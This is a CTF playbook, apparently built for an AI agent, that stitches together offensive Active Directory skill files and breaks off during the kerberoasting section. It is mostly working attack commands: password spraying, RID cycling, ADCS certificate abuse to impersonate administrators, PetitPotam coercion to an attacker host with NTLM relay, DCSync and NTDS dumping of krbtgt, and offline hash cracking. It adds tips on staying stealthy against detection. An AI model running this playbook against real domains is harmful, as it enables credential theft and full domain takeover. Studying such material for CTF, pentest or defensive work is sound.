# ad CTF Playbook

This playbook is a flat markdown conversion of vendored CTF skill packs.
Provenance and source commits are recorded in skills/PROVENANCE.md.
Use this strategy first; keep durable findings in notes.md and rely on the
pre-computed artifact triage for file facts before running repeated discovery.


## Source: Salman0x01-ctf-ai-agent-skills/instructions/active-directory/ad-enum-bloodhound.md

---
name: ad-enum-bloodhound
category: active-directory
triggers: ["bloodhound", "sharphound", "bloodhound-python", "AD enumeration", "no creds", "null session", "RID cycling", "rid-brute", "ldap enum", "nxc smb", "attack path", "domain recon"]
tools: ["netexec/nxc", "bloodhound-python", "SharpHound", "BloodHound CE", "impacket", "ldapsearch", "kerbrute", "enum4linux-ng"]
priority: high
description: Initial Active Directory enumeration from zero access to first credentials, then BloodHound collection and attack-path analysis.
---
# AD Enumeration and BloodHound Attack-Path Mapping

## Trigger context
Use when you have network reach to a domain but limited/no context: an IP range, a DC, maybe an unauthenticated SMB/LDAP surface, or a single low-priv credential. Goal is to move from "no creds" -> "valid creds" -> "graph of privilege escalation paths." This is the entry node for almost every AD engagement.

## Objective
1. Identify the DC(s), domain FQDN, and naming context.
2. Obtain a first valid credential (guessed, sprayed, coerced, or roasted).
3. Collect BloodHound data authenticated as that principal.
4. Analyze the graph to select the shortest path to Domain Admin / target object.

## Methodology (decision tree)
```
Do you have ANY valid domain credential?
├── NO
│   ├── SMB null/guest session allowed?  → RID cycling → user list
│   ├── LDAP anonymous bind allowed?      → dump users/naming context
│   ├── Got a user list?                  → AS-REP roast (no preauth) → maybe hash
│   │                                     → password spray (Spring2026!, <Season><Year>!)
│   └── Coercion possible (Responder)?    → capture/relay NetNTLM
└── YES
    ├── Run bloodhound-python -c all      → ingest into BloodHound CE
    ├── Mark owned principals             → run "Shortest paths to Domain Admins"
    └── Enumerate edges to abuse: Kerberoast, DCSync, GenericAll, ADCS ESC, RBCD
```

## Commands & payloads
```bash
# --- Host / service discovery ---
nxc smb 10.10.10.0/24                     # sweep, shows hostname/domain/signing/OS
nxc smb 10.10.10.10                       # single DC: note "signing:False" (relay candidate)
nxc ldap 10.10.10.10                      # LDAP + naming context + domain functional level

# --- Unauthenticated enumeration (null / guest) ---
nxc smb DC_IP -u '' -p '' --shares --users --pass-pol
nxc smb DC_IP -u 'guest' -p '' --rid-brute 10000      # RID cycling -> usernames
enum4linux-ng -A DC_IP
ldapsearch -x -H ldap://DC_IP -b "DC=corp,DC=local" -s sub "(objectClass=user)" sAMAccountName

# --- Validate / discover users (Kerberos, no lockout on bad user) ---
kerbrute userenum -d corp.local --dc DC_IP users.txt
kerbrute passwordspray -d corp.local --dc DC_IP users.txt 'Spring2026!'

# --- Password spray with a credential set (WATCH lockout policy first) ---
nxc smb DC_IP -u users.txt -p 'Welcome1!' --continue-on-success
# ^ confirm --pass-pol lockoutThreshold before spraying

# --- Validate a credential set ---
nxc smb DC_IP -u jdoe -p 'Passw0rd!'                 # "[+] ... (Pwn3d!)" = local admin
nxc ldap DC_IP -u jdoe -p 'Passw0rd!'                # LDAP bind works = domain creds valid

# --- BloodHound collection (Linux, remote, no agent on target) ---
bloodhound-python -d corp.local -u jdoe -p 'Passw0rd!' -ns DC_IP -c all --zip
bloodhound-python -d corp.local -u jdoe -p 'Passw0rd!' -ns DC_IP -c DCOnly --zip   # stealthier
bloodhound-python -d corp.local -u jdoe --hashes :NTHASH -ns DC_IP -c all --zip    # pass-the-hash
bloodhound-python -d corp.local -u jdoe -k -no-pass -ns DC_IP -c all --zip         # kerberos ccache

# --- Ingest ---
# Start BloodHound CE:  docker compose up  (or use provided instance)
# Drag the *.zip / *.json into the GUI "Upload" panel.
```

Windows equivalents:
```powershell
# SharpHound collector on a domain-joined / runas box
SharpHound.exe -c All --zipfilename loot.zip
SharpHound.exe -c DCOnly --zipfilename loot.zip       # LDAP-only, stealthier
# or the PowerShell ingestor
Import-Module .\SharpHound.ps1; Invoke-BloodHound -CollectionMethod All -ZipFileName loot.zip
# ADModule / PowerView for manual enum
Get-DomainUser -SPN | select samaccountname          # kerberoastable
Get-DomainUser -PreauthNotRequired | select samaccountname   # AS-REP roastable
Get-DomainComputer -Unconstrained | select name      # unconstrained delegation → coerce+TGT
Find-InterestingDomainAcl -ResolveGUIDs              # dangerous ACLs
```

High-value BloodHound Cypher queries (paste into the CE search):
```
// Everything an owned user can reach
MATCH p=shortestPath((n {owned:true})-[*1..]->(m)) RETURN p
// Kerberoastable users on a path to DA
MATCH (u:User {hasspn:true}) MATCH p=shortestPath((u)-[*1..]->(g:Group)) WHERE g.name STARTS WITH "DOMAIN ADMINS" RETURN p
// Principals with DCSync
MATCH p=(n)-[:DCSync|GetChanges|GetChangesAll*1..]->(d:Domain) RETURN p
// Computers with unconstrained delegation
MATCH (c:Computer {unconstraineddelegation:true}) RETURN c
```

Post-collection enumeration to fill gaps BloodHound may miss:
```bash
nxc smb DC_IP -u jdoe -p 'Passw0rd!' --shares            # readable/writable shares (loot creds)
nxc smb DC_IP -u jdoe -p 'Passw0rd!' -M spider_plus      # crawl shares for files
nxc ldap DC_IP -u jdoe -p 'Passw0rd!' -M user-desc       # passwords in description fields
nxc ldap DC_IP -u jdoe -p 'Passw0rd!' -M laps            # readable LAPS passwords
nxc smb DC_IP -u jdoe -p 'Passw0rd!' -M gpp_password     # cPassword in SYSVOL (MS14-025)
```

## Branching logic
- `signing:False` on the DC or a member -> pivot to **ntlm-relay-coerce**.
- User list obtained but no password -> try **asreproasting** first (no creds needed), then spray.
- First credential obtained -> ALWAYS run BloodHound before manual escalation; it reveals non-obvious ACL edges.
- BloodHound shows an edge you own on a user/computer:
  - `MemberOf`/`GenericAll`/`GenericWrite`/`WriteDACL` on user -> targeted **kerberoasting** or reset password.
  - `AddKeyCredentialLink` / `GenericWrite` on computer -> Shadow Credentials (see adcs-esc / UnPAC).
  - `GetChanges`+`GetChangesAll` -> **dcsync-dump**.
  - `AllowedToDelegate` / write on `msDS-AllowedToActOnBehalfOfOtherIdentity` -> RBCD (see ntlm-relay-coerce / pth-ptt-lateral).
- ADCS present (Cert Publishers, PKI objects, `pKIEnrollmentService`) -> run **adcs-esc** (`certipy find -vulnerable`).

## Common pitfalls
- Clock skew breaks Kerberos: `sudo ntpdate DC_IP` or `faketime` before `-k` operations (KRB_AP_ERR_SKEW).
- Wrong DNS: always pass `-ns DC_IP` / set `/etc/resolv.conf` to the DC, or name resolution silently fails.
- Password spraying without checking `lockoutThreshold` locks the domain and burns the engagement.
- BloodHound "Default" vs "All": `All` excludes `LoggedOn`; use `Session`/`LoggedOn` separately if you need live sessions.
- Legacy BloodHound (4.x) vs BloodHound CE use different ingestor versions — match `bloodhound-python`/SharpHound output to the GUI version.
- Case-sensitivity: BloodHound stores names UPPERCASE@DOMAIN; mark owned users exactly.

## Proof / verification
- `nxc` prints `[+]` for valid creds and `(Pwn3d!)` when the account is local admin.
- BloodHound path query returns a rendered graph from an owned node to `DOMAIN ADMINS@CORP.LOCAL`.
- Save the collection zip and a screenshot/JSON of the chosen path as evidence.

## Cross-references
- `asreproasting.md`, `kerberoasting.md` — turn a user list into crackable hashes.
- `ntlm-relay-coerce.md` — when SMB signing is off.
- `dcsync-dump.md` — cash out replication rights.
- `adcs-esc.md` — certificate-based escalation edges.
- `pth-ptt-lateral.md` — move with the hashes/tickets you recover.

## Credible sources
- https://github.com/dirkjanm/BloodHound.py
- https://bloodhound.specterops.io/collect-data/enterprise-collection/sharphound
- https://www.netexec.wiki/smb-protocol/enumeration/enumerate-users-by-bruteforcing-rid
- https://www.thehacker.recipes/ad/recon/bloodhound
- https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/index.html

## Source: Salman0x01-ctf-ai-agent-skills/instructions/active-directory/adcs-esc.md

---
name: adcs-esc
category: active-directory
triggers: ["adcs", "certipy", "ESC1", "ESC2", "ESC3", "ESC4", "ESC8", "certificate template", "pass the cert", "UnPAC the hash", "shadow credentials", "PKINIT", "web enrollment", "certfnsh"]
tools: ["certipy", "impacket-ntlmrelayx", "PKINITtools", "certipy-ad", "bloodyAD", "Rubeus"]
priority: high
description: Enumerate and exploit Active Directory Certificate Services misconfigurations (ESC1-ESC8) to obtain certificates that authenticate as privileged users.
---
# ADCS Certificate Abuse (ESC1-ESC8)

## Trigger context
An Active Directory Certificate Services CA is present and a certificate template (or the CA itself) is misconfigured. A vulnerable template lets a low-priv user request a certificate that authenticates (via PKINIT) as ANY user — commonly a Domain Admin or a DC. Certipy automates discovery and exploitation. This is one of the most reliable domain-takeover paths.

## Objective
`certipy find -vulnerable` to identify an ESC, request a certificate impersonating a privileged principal, then `certipy auth` to obtain that principal's TGT and NT hash (UnPAC-the-hash) for full compromise.

## Methodology (decision tree)
```
certipy find -vulnerable → which ESC?
├── ESC1  → template allows requester-supplied SAN + client auth EKU + low-priv enroll
│           → certipy req ... -upn administrator@corp.local → auth → DA
├── ESC2  → template has Any Purpose / no EKU → use as ESC3 or subordinate CA abuse
├── ESC3  → Enrollment Agent EKU → request "on behalf of" a privileged user
├── ESC4  → you have write over the template ACL → make it ESC1, exploit, restore
├── ESC6  → CA has EDITF_ATTRIBUTESUBJECTALTNAME2 → SAN injectable on ANY template
├── ESC7  → you control CA roles (ManageCA/ManageCertificates) → approve/enable → escalate
└── ESC8  → CA Web Enrollment (HTTP) + no EPA → relay coerced DC auth → DC cert (see ntlm-relay-coerce)
```

## Commands & payloads
```bash
# --- Enumerate ---
certipy find -u jdoe@corp.local -p 'Passw0rd!' -dc-ip DC_IP -stdout -vulnerable
certipy find -u jdoe@corp.local -p 'Passw0rd!' -dc-ip DC_IP           # full JSON/BloodHound output

# --- ESC1: requester supplies SAN, impersonate a DA ---
certipy req -u jdoe@corp.local -p 'Passw0rd!' -dc-ip DC_IP \
    -target CA_HOST -ca 'CORP-CA' -template 'VulnTemplate' -upn administrator@corp.local
# → writes administrator.pfx

# --- Authenticate with the cert: get TGT + NT hash (UnPAC-the-hash) ---
certipy auth -pfx administrator.pfx -dc-ip DC_IP
# → prints NT hash for administrator and writes a .ccache

# --- 2022+ mapping: strong cert mapping may need a SID ---
certipy req -u jdoe@corp.local -p 'Passw0rd!' -target CA_HOST -ca 'CORP-CA' \
    -template 'VulnTemplate' -upn administrator@corp.local -sid S-1-5-21-...-500

# --- ESC3: enrollment agent, request on behalf of admin ---
certipy req -u jdoe@corp.local -p 'Passw0rd!' -target CA_HOST -ca 'CORP-CA' -template 'EnrollmentAgent'
certipy req -u jdoe@corp.local -p 'Passw0rd!' -target CA_HOST -ca 'CORP-CA' -template 'User' \
    -on-behalf-of 'corp\administrator' -pfx enrollmentagent.pfx

# --- ESC4: fix a writable template into ESC1, exploit, then restore ---
certipy template -u jdoe@corp.local -p 'Passw0rd!' -template 'VulnTemplate' -write-default-configuration
# ... run ESC1 req/auth ... then:
certipy template -u jdoe@corp.local -p 'Passw0rd!' -template 'VulnTemplate' -write-default-configuration -restore VulnTemplate.json

# --- ESC8: relay coerced DC auth to Web Enrollment (see ntlm-relay-coerce.md) ---
impacket-ntlmrelayx -t http://CA_HOST/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
python3 PetitPotam.py ATTACKER_IP DC_IP        # coerce DC → relay → DC$ cert
certipy auth -pfx dc.pfx -dc-ip DC_IP          # → DC$ hash → DCSync

# --- Shadow Credentials (ESC-adjacent: write on target's msDS-KeyCredentialLink) ---
certipy shadow auto -u jdoe@corp.local -p 'Passw0rd!' -account victimuser -dc-ip DC_IP
# → adds a key credential, authenticates via PKINIT, returns victim's NT hash
```

Windows equivalents: `Certify.exe find /vulnerable`, `Certify.exe request /ca:CA_HOST\CORP-CA /template:VulnTemplate /altname:administrator`, then `Rubeus.exe asktgt /user:administrator /certificate:cert.pfx /getcredentials` (UnPAC-the-hash). `Whisker.exe add /target:victim` for Shadow Credentials.

## Branching logic
- ESC1/ESC6 give a direct DA/DC impersonation cert -> `certipy auth` -> NT hash -> `dcsync-dump.md`.
- ESC8 requires coercion -> chain with `ntlm-relay-coerce.md`; the resulting DC$ cert -> DCSync.
- Cert obtained but auth fails with `KDC_ERR_CLIENT_NAME_MISMATCH` (post-2022 strong mapping) -> re-request with `-sid` of the target.
- Only have a PFX (no password recovery) -> "Pass-the-Cert": use the cert directly for LDAP/PKINIT (e.g. `certipy auth` -> TGT, then Pass-the-Ticket in pth-ptt-lateral).
- Write over a computer's `msDS-KeyCredentialLink` -> Shadow Credentials (`certipy shadow auto`) instead of a template ESC.

ESC quick-reference (what `certipy find -vulnerable` flags and the abuse primitive):
```
ESC1  Template: ENROLLEE_SUPPLIES_SUBJECT + client-auth EKU + low-priv enroll  → -upn <admin>
ESC2  Template: Any Purpose EKU (or no EKU)                                     → use like ESC3
ESC3  Template: Certificate Request Agent EKU                                   → -on-behalf-of
ESC4  Template: writable ACL (GenericWrite/WriteDacl/Owner)                     → make ESC1, restore
ESC5  Writable PKI object / CA computer object                                 → template/CA takeover
ESC6  CA flag EDITF_ATTRIBUTESUBJECTALTNAME2                                    → SAN on ANY template
ESC7  CA role ManageCA / ManageCertificates                                    → approve/enable, then ESC1
ESC8  CA Web Enrollment over HTTP, no EPA                                       → relay coerced auth
ESC9/10 weak/no cert mapping (szOID / StrongCertificateBindingEnforcement)     → shadow creds + upn swap
ESC11 IF_ENFORCEENCICERTREQUEST off on ICertPassage RPC                        → relay to RPC endpoint
```

## Common pitfalls
- Clock skew breaks PKINIT -> sync to DC.
- `certipy` version differences: newer (4.x/5.x) unify `req`/`auth`; verify with `certipy version`. Flags shown are 4.x.
- CA host vs DC: `-target` is the CA server, `-dc-ip` is the DC — don't swap them.
- Strong certificate mapping (KB5014754, enforced 2023+) may require the `-sid` extension in the request.
- ESC8 needs Web Enrollment endpoint reachable over HTTP and EPA not enforced; HTTPS-only + EPA blocks it.
- The `.pfx` may be password-protected; certipy handles it, but note the password if prompted.

## Proof / verification
- `certipy auth -pfx administrator.pfx` prints `Got hash for 'administrator@corp.local': aad3b...:NTHASH`.
- Validate: `nxc smb DC_IP -u administrator -H NTHASH` -> `(Pwn3d!)`.
- Or use the emitted `.ccache`: `KRB5CCNAME=administrator.ccache nxc smb DC_HOST_FQDN -k`.

## Cross-references
- `ntlm-relay-coerce.md` — ESC8 coercion + relay chain.
- `dcsync-dump.md` — cash out the recovered admin/DC hash.
- `pth-ptt-lateral.md` — Pass-the-Cert / Pass-the-Ticket with the emitted ccache.
- `ad-enum-bloodhound.md` — spot ADCS objects and write-access edges to templates.

## Credible sources
- https://www.thehacker.recipes/ad/movement/ad-cs/
- https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.html
- https://github.com/ly4k/Certipy
- https://posts.specterops.io/certified-pre-owned-d95910965cd2
- https://www.netexec.wiki/ldap-protocol/find-adcs-servers

## Source: Salman0x01-ctf-ai-agent-skills/instructions/active-directory/asreproasting.md

---
name: asreproasting
category: active-directory
triggers: ["asreproast", "AS-REP", "AS-REP roasting", "GetNPUsers", "DONT_REQ_PREAUTH", "no preauth", "hashcat 18200", "krb5asrep", "preauth disabled"]
tools: ["impacket-GetNPUsers", "netexec/nxc", "Rubeus", "kerbrute", "hashcat", "john"]
priority: high
description: Recover crackable AS-REP hashes from accounts that have Kerberos pre-authentication disabled, often with no credentials required.
---
# AS-REP Roasting

## Trigger context
Accounts with `DONT_REQ_PREAUTH` (UF_DONT_REQUIRE_PREAUTH) set let anyone request an AS-REP without proving knowledge of the password. The AS-REP contains data encrypted with the account's key, crackable offline. Works with NO credentials if you have a username list; even better with creds to enumerate the flag across the domain.

## Objective
Find accounts with pre-auth disabled, request their AS-REP, and crack it offline (hashcat mode 18200) to recover the account's plaintext password.

## Methodology (decision tree)
```
Do you have valid domain creds?
├── YES → GetNPUsers with creds → LDAP query finds ALL preauth-disabled accounts → roast
└── NO  → Do you have a username list? (RID cycling / kerbrute / OSINT)
          ├── YES → GetNPUsers -usersfile users.txt -no-pass → roast whoever is vulnerable
          └── NO  → get a user list first (ad-enum-bloodhound.md), or fall back to spray
Cracked?
├── YES → new creds → re-run BloodHound / try kerberoasting / lateral movement
└── NO  → move to kerberoasting or coercion paths
```

## Commands & payloads
```bash
# --- No creds: test a user list (accounts WITH preauth just error, harmless) ---
impacket-GetNPUsers corp.local/ -no-pass -usersfile users.txt -format hashcat -outputfile asrep.hashes -dc-ip DC_IP

# --- With valid creds: enumerate + request all vulnerable accounts ---
impacket-GetNPUsers corp.local/jdoe:'Passw0rd!' -request -format hashcat -outputfile asrep.hashes -dc-ip DC_IP

# --- Single known target, no creds ---
impacket-GetNPUsers corp.local/svc_backup -no-pass -format hashcat -dc-ip DC_IP

# --- NetExec module (needs creds; queries LDAP for the flag then roasts) ---
nxc ldap DC_IP -u jdoe -p 'Passw0rd!' --asreproast asrep.hashes

# --- Generate a user list first if you lack one ---
nxc smb DC_IP -u 'guest' -p '' --rid-brute 10000 | grep SidTypeUser
kerbrute userenum -d corp.local --dc DC_IP users.txt

# --- Crack (Kerberos 5 AS-REP etype 23 / RC4-HMAC) ---
hashcat -m 18200 -a 0 asrep.hashes /usr/share/wordlists/rockyou.txt
hashcat -m 18200 asrep.hashes rockyou.txt -r /usr/share/hashcat/rules/best64.rule
john --format=krb5asrep --wordlist=rockyou.txt asrep.hashes
```

Windows equivalents:
```powershell
# Rubeus
Rubeus.exe asreproast /format:hashcat /outfile:asrep.hashes
Rubeus.exe asreproast /user:svc_backup /format:hashcat
# PowerView: find the flag
Get-DomainUser -PreauthNotRequired | select samaccountname
```

Targeted AS-REP roasting (you have GenericWrite/GenericAll over a victim, BloodHound edge):
```bash
# Flip DONT_REQ_PREAUTH on the victim, roast, then restore
bloodyAD -d corp.local -u jdoe -p 'Passw0rd!' --host DC_IP add uac victimuser -f DONT_REQ_PREAUTH
impacket-GetNPUsers corp.local/ -no-pass -usersfile <(echo victimuser) -format hashcat -dc-ip DC_IP
bloodyAD -d corp.local -u jdoe -p 'Passw0rd!' --host DC_IP remove uac victimuser -f DONT_REQ_PREAUTH
```

Building the user list (prerequisite when you have no creds):
```bash
# from RID cycling (null/guest session)
nxc smb DC_IP -u 'guest' -p '' --rid-brute 10000 | grep -oP '\\\\K[^ ]+' > users.txt
# from kerbrute (validates existence, no lockout)
kerbrute userenum -d corp.local --dc DC_IP /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt
# from LDAP anonymous bind
ldapsearch -x -H ldap://DC_IP -b "DC=corp,DC=local" "(objectClass=user)" sAMAccountName | grep sAMAccountName
```

## Branching logic
- Hash format `$krb5asrep$23$...` -> hashcat mode 18200 (RC4). AES AS-REP (etype 17/18) is rare; use 18200 only for etype 23.
- No creds + user list -> use `-no-pass`; only preauth-disabled users return a hash, the rest just print "doesn't have UF_DONT_REQUIRE_PREAUTH set" (expected, not an error).
- Cracked -> pivot to `kerberoasting.md` (now you can enumerate SPNs authenticated) and re-run BloodHound as the new principal.
- Have write access but no naturally-vulnerable account -> targeted AS-REP roasting (flip the flag, roast, restore).

## Common pitfalls
- Clock skew breaks the AS exchange -> sync to DC before running.
- Wrong `-format` (default is john-ish); pass `-format hashcat` for `-m 18200`.
- `-usersfile` must be bare `sAMAccountName` per line, no domain prefix.
- Requesting is logged as Event 4768 with preauth type 0 — noisy if you enumerate many; single-target is quieter.
- AS-REP roasting only helps if such accounts exist; absence is common in hardened domains — don't burn time, pivot.

OPSEC / detection notes:
- Requests appear as Event 4768 with pre-auth type 0; a burst across many users is a strong detection signal.
- Single-target `-no-pass` requests are quiet; mass roasting of a full user list is not.
- No naturally-vulnerable accounts is common in hardened domains — don't over-invest; pivot to spraying/coercion.

## Proof / verification
- `hashcat -m 18200 asrep.hashes --show` reveals plaintext.
- Confirm: `nxc smb DC_IP -u svc_backup -p 'CrackedPass'` -> `[+]`.

## Cross-references
- `ad-enum-bloodhound.md` — build the user list (RID cycling / kerbrute) and analyze the cracked account.
- `kerberoasting.md` — the with-creds sibling; run it next once you have a password.
- `pth-ptt-lateral.md` — reuse recovered credentials.

## Credible sources
- https://www.thehacker.recipes/ad/movement/kerberos/asreproast
- https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/asreproast.html
- https://www.netexec.wiki/ldap-protocol/asreproasting
- https://hashcat.net/wiki/doku.php?id=example_hashes
- https://github.com/GhostPack/Rubeus#asreproast

## Source: Salman0x01-ctf-ai-agent-skills/instructions/active-directory/dcsync-dump.md

---
name: dcsync-dump
category: active-directory
triggers: ["dcsync", "secretsdump", "ntds", "ntds.dit", "DRSUAPI", "GetChanges", "GetChangesAll", "krbtgt", "dump hashes", "replication rights", "domain dump"]
tools: ["impacket-secretsdump", "netexec/nxc", "mimikatz", "certipy", "vssadmin", "ntdsutil"]
priority: high
description: Abuse directory-replication rights (or DC admin) to pull all domain credential material, including krbtgt, via DCSync or NTDS.dit dumping.
---
# DCSync and NTDS Dumping

## Trigger context
This is usually the cash-out step. You have either (a) an account with `DS-Replication-Get-Changes` + `DS-Replication-Get-Changes-All` (GetChanges/GetChangesAll — held by DA/EA/DCs by default, or granted via ACL abuse), or (b) admin on a DC. Either lets you extract every account's NT hash, including `krbtgt` (which enables Golden Tickets).

## Objective
Extract domain credential material:
- Targeted DCSync of a single high-value account (e.g. `Administrator`, `krbtgt`).
- Full domain dump (all users' NT hashes, Kerberos keys, cleartext where reversible).

## Methodology (decision tree)
```
Do you have replication rights (GetChanges + GetChangesAll)?  (check BloodHound "DCSync" edge)
├── YES → secretsdump -just-dc (remote DRSUAPI, no code exec on DC needed)
│         ├── Just need krbtgt for golden ticket → -just-dc-user krbtgt
│         └── Full sweep → -just-dc → parse .ntds
└── NO, but admin on the DC?
          ├── secretsdump ADMIN@DC (SAM+LSA+NTDS via remote registry/vss)
          └── On-box: ntdsutil / vssadmin snapshot → copy NTDS.dit + SYSTEM → offline parse
No rights at all? → get them first: ACL abuse (WriteDACL on domain) grants DCSync, or ESC8/relay → DA
```

## Commands & payloads
```bash
# --- Remote DCSync via DRSUAPI (needs replication rights; no shell on DC) ---
impacket-secretsdump -just-dc corp.local/jdoe:'Passw0rd!'@DC_IP -outputfile domain_dump
impacket-secretsdump -just-dc-ntlm corp.local/jdoe:'Passw0rd!'@DC_IP     # NT hashes only, faster
impacket-secretsdump -just-dc-user krbtgt corp.local/jdoe:'Passw0rd!'@DC_IP   # single account

# --- With NT hash (pass-the-hash) or Kerberos ticket ---
impacket-secretsdump -just-dc -hashes :NTHASH corp.local/jdoe@DC_IP
KRB5CCNAME=jdoe.ccache impacket-secretsdump -k -no-pass -just-dc corp.local/jdoe@DC_HOST_FQDN

# --- Full box dump when you are LOCAL ADMIN on the DC (SAM + LSA + NTDS) ---
impacket-secretsdump corp.local/Administrator:'AdminPass'@DC_IP
impacket-secretsdump -hashes :NTHASH ADMINISTRATOR@DC_IP    # PtH to admin box

# --- NetExec: DCSync / NTDS dump ---
nxc smb DC_IP -u jdoe -p 'Passw0rd!' -M dcsync                     # uses replication rights
nxc smb DC_IP -u Administrator -p 'AdminPass' --ntds               # dump NTDS.dit (needs DC admin)
nxc smb DC_IP -u Administrator -H NTHASH --ntds --user krbtgt      # targeted
```

Windows equivalents:
```powershell
# Mimikatz DCSync (needs replication rights)
mimikatz # lsadump::dcsync /domain:corp.local /user:krbtgt
mimikatz # lsadump::dcsync /domain:corp.local /all /csv
# On-DC NTDS extraction (local admin on DC)
ntdsutil "activate instance ntds" "ifm" "create full C:\temp\ifm" quit quit
vssadmin create shadow /for=C:      # then copy NTDS.dit + SYSTEM hive, parse offline
secretsdump.py -ntds ntds.dit -system SYSTEM LOCAL    # offline parse of collected files
```

## Branching logic
- Need domain persistence / Golden Ticket -> grab `krbtgt` NT hash + domain SID, then forge (see pth-ptt-lateral).
- Only want one admin's hash to move -> `-just-dc-user Administrator` -> pass-the-hash.
- No replication rights but BloodHound shows `WriteDACL`/`GenericAll` on the domain object -> grant yourself DCSync:
  ```bash
  # e.g. via bloodyAD / dacledit
  dacledit.py -action write -rights DCSync -principal jdoe -target-dn 'DC=corp,DC=local' corp.local/jdoe:'Passw0rd!'
  ```
- Got a DC machine cert (ESC8) -> `certipy auth -pfx dc.pfx` gives the DC's hash/TGT -> then DCSync.

Parsing and reusing the dump:
```bash
# extract just NThashes (user:nthash) for a hashcat/PtH sweep
awk -F: '{print $1":"$4}' domain_dump.ntds > nt_hashes.txt
# spray the pulled hashes across the estate (find where each is local admin)
nxc smb 10.10.10.0/24 -u Administrator -H NTHASH --local-auth
# grab the domain SID (needed for golden tickets)
impacket-lookupsid corp.local/jdoe:'Passw0rd!'@DC_IP 0 | grep 'Domain SID'
```

## Common pitfalls
- Relayed NTLM cannot DCSync: DRSUAPI always requires signing (only works vs Zerologon-vulnerable DCs). Use replication rights over an authenticated channel instead.
- `-just-dc` requires BOTH GetChanges and GetChangesAll; GetChanges alone is insufficient.
- Kerberos runs need the DC's FQDN (not IP) and correct clock; skew -> failure.
- Dumping full NTDS is loud (Event 4662 on the DC); prefer targeted `-just-dc-user` when you only need one account.
- Offline NTDS parse needs the matching `SYSTEM` hive from the same host — the boot key differs per machine.
- `machine$` and `krbtgt` hashes are shown in the `.ntds`; `krbtgt` never changes unless reset (reset it TWICE to invalidate golden tickets — defensive note).

OPSEC / detection notes:
- DCSync via DRSUAPI from a non-DC source IP is highly anomalous (Event 4662 with the replication GUIDs); a single targeted `-just-dc-user` is far quieter than a full sweep.
- Full NTDS extraction on-box (ntdsutil/vss) touches shadow copies and is EDR-visible.
- After grabbing `krbtgt`, resist forging immediately in noisy engagements — the hash alone is enough leverage.

## Proof / verification
- Output `domain_dump.ntds` contains lines `user:RID:LMHASH:NTHASH:::`.
- Validate a pulled hash: `nxc smb DC_IP -u Administrator -H NTHASH` -> `(Pwn3d!)`.
- `krbtgt` line present + domain SID (from `nxc ... --rid-brute` or `lookupsid`) = golden-ticket ready.

## Cross-references
- `pth-ptt-lateral.md` — use dumped NT hashes (PtH) and forge Golden/Silver tickets with krbtgt.
- `adcs-esc.md` / `ntlm-relay-coerce.md` — how ESC8/relay yields a DC identity to DCSync with.
- `ad-enum-bloodhound.md` — confirm the DCSync edge before attempting.

## Credible sources
- https://www.thehacker.recipes/ad/movement/credentials/dumping/dcsync
- https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/dcsync.html
- https://www.netexec.wiki/smb-protocol/obtaining-credentials/dump-ntds
- https://github.com/fortra/impacket/blob/master/examples/secretsdump.py
- https://adsecurity.org/?p=1729

## Source: Salman0x01-ctf-ai-agent-skills/instructions/active-directory/kerberoasting.md

---
name: kerberoasting
category: active-directory
triggers: ["kerberoast", "kerberoasting", "GetUserSPNs", "SPN", "servicePrincipalName", "TGS-REP", "hashcat 13100", "krb5tgs", "Rubeus kerberoast", "targeted kerberoast"]
tools: ["impacket-GetUserSPNs", "netexec/nxc", "Rubeus", "hashcat", "john"]
priority: high
description: Request TGS tickets for SPN-bearing accounts and crack them offline to recover service-account plaintext passwords.
---
# Kerberoasting

## Trigger context
You hold any valid domain credential (even a low-priv user) and want to escalate by cracking a service account. Any authenticated user can request a TGS for any account with a `servicePrincipalName`; the ticket is encrypted with the service account's key, so it can be cracked offline. High value because service accounts are frequently over-privileged and have weak, rarely-rotated passwords.

## Objective
Enumerate accounts with SPNs, request their TGS-REP tickets, and crack them offline (hashcat mode 13100) to recover plaintext service-account credentials.

## Methodology (decision tree)
```
Have valid domain creds (pw / hash / ticket)?
├── YES → GetUserSPNs -request → collect TGS hashes → hashcat -m 13100
│         ├── Cracked?  → new creds → re-run BloodHound as that account
│         └── AES-only? → slower; still crack, or force RC4 if downgrade possible
└── NO  → do you have GenericWrite/GenericAll over a target user? (BloodHound)
          └── YES → "Targeted Kerberoasting": set an SPN on the victim → roast → remove SPN
          └── NO  → no preauth account? try AS-REP roasting instead (asreproasting.md)
```

## Commands & payloads
```bash
# --- Enumerate SPN accounts only (no ticket request) ---
impacket-GetUserSPNs corp.local/jdoe:'Passw0rd!' -dc-ip DC_IP

# --- Request tickets and save hashcat-format hashes ---
impacket-GetUserSPNs -request -dc-ip DC_IP -outputfile kerb.hashes corp.local/jdoe:'Passw0rd!'

# --- With NT hash (pass-the-hash) or Kerberos ticket ---
impacket-GetUserSPNs -request -hashes :NTHASH -dc-ip DC_IP corp.local/jdoe -outputfile kerb.hashes
KRB5CCNAME=jdoe.ccache impacket-GetUserSPNs -k -no-pass -dc-ip DC_IP corp.local/jdoe -request

# --- Request one specific account (quieter) ---
impacket-GetUserSPNs -request-user svc_sql -dc-ip DC_IP corp.local/jdoe:'Passw0rd!' -outputfile sql.hash

# --- No pre-auth roasting (only user list, no creds; needs a target user w/o preauth) ---
impacket-GetUserSPNs -no-preauth targetuser -usersfile users.txt -dc-host dc.corp.local corp.local/

# --- NetExec module (writes hashes to file) ---
nxc ldap DC_IP -u jdoe -p 'Passw0rd!' --kerberoasting kerb.hashes

# --- Crack (RC4-HMAC / etype 23) ---
hashcat -m 13100 -a 0 kerb.hashes /usr/share/wordlists/rockyou.txt
hashcat -m 13100 kerb.hashes rockyou.txt -r /usr/share/hashcat/rules/best64.rule
# AES256 TGS (etype 18) uses hashcat mode 19700; AES128 (etype 17) = 19600
john --format=krb5tgs --wordlist=rockyou.txt kerb.hashes
```

Windows equivalents:
```powershell
# Rubeus (on a domain-joined / runas host)
Rubeus.exe kerberoast /outfile:kerb.hashes
Rubeus.exe kerberoast /user:svc_sql /outfile:sql.hash
Rubeus.exe kerberoast /rc4opsec        # only roast RC4-supported accounts (evade AES honeypots)
Rubeus.exe kerberoast /tgtdeleg        # request without touching preauth (stealth)
# PowerView SPN discovery
Get-DomainUser -SPN | select samaccountname,serviceprincipalname
```

Targeted kerberoasting (you have write over a victim user):
```bash
# Set an SPN, roast, then clean up
